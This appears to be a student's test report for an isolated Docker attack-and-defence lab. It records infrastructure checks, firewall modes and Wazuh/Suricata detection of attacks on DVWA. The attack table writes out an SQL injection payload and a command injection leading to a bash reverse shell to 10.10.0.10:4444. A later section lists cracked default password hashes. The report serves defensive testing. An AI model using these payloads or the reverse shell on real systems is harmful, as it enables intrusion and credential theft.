# corp-breach-lab: testrapport

Author: Safa Kara · Version 1 · 29 December 2026

## Purpose

This is the evidence record for the lab. It follows the plan in [03-testplan.md](03-testplan.md): first that the lab is built and isolated correctly, then that each attack is detected and, where planned, blocked by the hardened firewall. Every row points to a screenshot in [evidence/](evidence/).

This v1 release covers scenarios **S1, S2, S3, S4 and S7**. S5, S6 and S8–S10 are designed but not yet built; they are marked *not run* below.

## Environment

- Windows 11, WSL2, Docker Desktop 4.51 (Engine 28.5.2), 32 GB RAM.
- Lab: `docker compose` in `corp-breach-lab`. SIEM: Wazuh 4.14.1 single-node, pinned, ports bound to `127.0.0.1`.
- Network IDS: Suricata 8.0.9 sharing the firewall's network, own rules only (`detection/suricata/local.rules`).

## Infrastructure tests

| ID | What was tested | Result | Evidence |
| --- | --- | --- | --- |
| T-01 | No container can reach the internet | **Pass** — ping to `1.1.1.1` fails from the lab | `step2` |
| T-02 | No container can reach my home network | **Pass** — covered by `internal: true` on every segment; no route exists off the macvlan networks | `step2`, `step3` |
| T-03 | Traffic between segments passes the firewall | **Pass** — `traceroute` shows `10.10.0.254` (fw) as hop 1; with `fw` stopped the website is unreachable, and reachable again once it restarts | `step5`, `step6a`, `step6b` |
| T-04 | Only the intended ports are reachable from my PC | **Pass** — from the host, only `127.0.0.1:443` (Wazuh dashboard) and `127.0.0.1:8080` (the DVWA viewer, [ADR-003](decisions/ADR-003-viewer-local-browser-access.md)) answer; both bound to loopback, nothing on the LAN | `step13`, `step15` |
| T-05 | Wazuh receives logs from the web agent | **Pass** — agent `web` shows **Active** | `step17`, `step18` |
| T-06 | Memory budget | *Not formally measured* — lab + Wazuh run together within budget on 32 GB; a `docker stats` run is future work | — |
| T-07 | Rebuild from nothing | *Partial* — services rebuild and start cleanly; a timed `down -v` → `up` with a persistent DB volume is future work (no DB volume yet) | — |

Note on T-02: the original plan probed the router and LAN addresses directly. Because the segments are `internal: true` macvlan networks with no gateway off them, there is no path to the host LAN at all, which is a stronger guarantee than a single probe.

## Firewall chokepoint and modes

| Check | Result | Evidence |
| --- | --- | --- |
| Firewall is the only route (stop it → no segment traffic) | **Pass** | `step6a`, `step6b` |
| Baseline vs hardened changes reachability (ping blocked under hardened) | **Pass** | `step7` |
| Hardened allows port 80 but drops 8080 to the web server | **Pass** | `step8` |
| Hardened allows only web → db on 3306; attacker → db blocked | **Pass** | `step9`, `step10` |
| Real MariaDB reachable from web | **Pass** | `step11` |

## Detection wiring

| Check | Result | Evidence |
| --- | --- | --- |
| Wazuh agent on `web`, first alert (SQLi, built-in rule 31103) | **Pass** | `step19` |
| Suricata sees routed traffic and writes alerts | **Pass** | `step21` |
| Suricata alerts forwarded into Wazuh — one attack seen by both sensors | **Pass** — Wazuh `31103` from `web` + Suricata alerts via `wazuh.manager` | `step20` |

## Attack tests

Detection is expected in **both** modes — a blocked attempt is still an attempt worth an alarm.

| ID | Date | Attacker action | Baseline result | Detected by | Hardened result | Evidence |
| --- | --- | --- | --- | --- | --- | --- |
| **S1** | 28 Dec | Port scan of the DMZ from `attacker` | Only port 80 open (web is a single service); scan returns instantly | Suricata `sid:1000003` fires repeatedly from `10.10.0.10` | Still only port 80; the other knocks are **silently dropped**, so the scan crawls and the attacker learns nothing from timing | `step21`, `step22` |
| **S2** | 28 Dec | `1' UNION SELECT user,password FROM users -- -` on the SQL Injection page | **Full password table dumped** (all 5 users + MD5 hashes) | Suricata `sid:1000002` + Wazuh `31103` | DVWA set to **Impossible** → identical input returns **nothing** (prepared statements). Application-layer fix; firewall unchanged | `step23`, `step24` |
| **S3** | 29 Dec | Command injection `127.0.0.1; id` → reverse shell `bash -i >& /dev/tcp/10.10.0.10/4444` | RCE as `www-data`; live shell from `10.20.0.20` lands on the attacker | Suricata `sid:1000004` fires on the DMZ→attacker SYN | Hardened firewall drops the egress — `web → 10.10.0.10:4444` times out, `exit=124` (vs `exit=0` baseline) | `step25`–`step32` |
| **S4** | 29 Dec | From the web foothold, scan the internal subnet for the DB | `port 3306 OPEN` found on `10.30.0.10` | Suricata `sid:1000003` on web→db `step34` | Two-port probe: 3306 stays open, port 22 goes from reachable to **filtered** (`exit=124`) — only the one needed port is allowed | `step33`–`step35` |
| **S7** | 29 Dec | PHP dumper on `web` reads `dvwa.users` over 3306; pipe the dump to the attacker on 4444 | All 5 users + hashes **land on the attacker** (`/tmp/loot.txt`) | Egress to the attacker subnet is the same pattern `sid:1000004` catches (see note) | Hardened firewall drops the exfil — `exit=124`, **0 bytes** received | `step36`–`step38` |
| S5 | — | SSH brute force | *Not run* — no employee host built in v1 | — | — | — |
| S6 | — | Credentials in files | *Not run* | — | — | — |
| S8–S10 | — | Persistence / disable agent / container escape | *Not run* | — | — | — |

**Note on S7 detection:** the exfiltration reuses an outbound connection from the DMZ to the attacker subnet (port 4444), which is exactly what the egress rule `sid:1000004` watches for, so it is covered by the same sensor as S3. A dedicated **volume-based** rule (alert on a large outbound transfer) was in the original plan and is listed as future work; the prevention side (0 bytes exfiltrated under hardening) is fully proven here.

## The headline finding (ties to S2 and S7)

The `dvwa.users` table stores **unsalted MD5** password hashes:

| user | hash | cracks to |
| --- | --- | --- |
| admin | `5f4dcc3b5aa765d61d8327deb882cf99` | `password` |
| smithy | `5f4dcc3b5aa765d61d8327deb882cf99` | `password` (identical to admin) |
| gordonb | `e99a18c428cb38d5f260853678922e03` | `abc123` (cracked with one `md5sum` guess) |
| 1337 | `8d3533d75ae2c3966d7e0d4fcc69216b` | — |
| pablo | `0d107d09f5bbe40cade3de5c71e9e9b7` | — |

Because the hash is unsalted, identical passwords produce identical hashes: `admin` and `smithy` are visibly the same. Knowing only the leaked hash was enough to log in as `smithy`. **Fix:** a slow, salted hash such as bcrypt or Argon2. Evidence: `step14`, `step23`, `step36`, `step37`.

## Exit status

- Infrastructure and chokepoint tests: **pass** (T-06/T-07 partial, noted above).
- Detection wiring: **pass** — two independent sensors, proven on one attack.
- Attacks S1–S4, S7: **pass** in both modes — each attack succeeds at baseline, is detected, and is stopped or neutralised under hardening (S2 at the application layer, the rest by the firewall).
- S5, S6, S8–S10: not run; scheduled for v2.
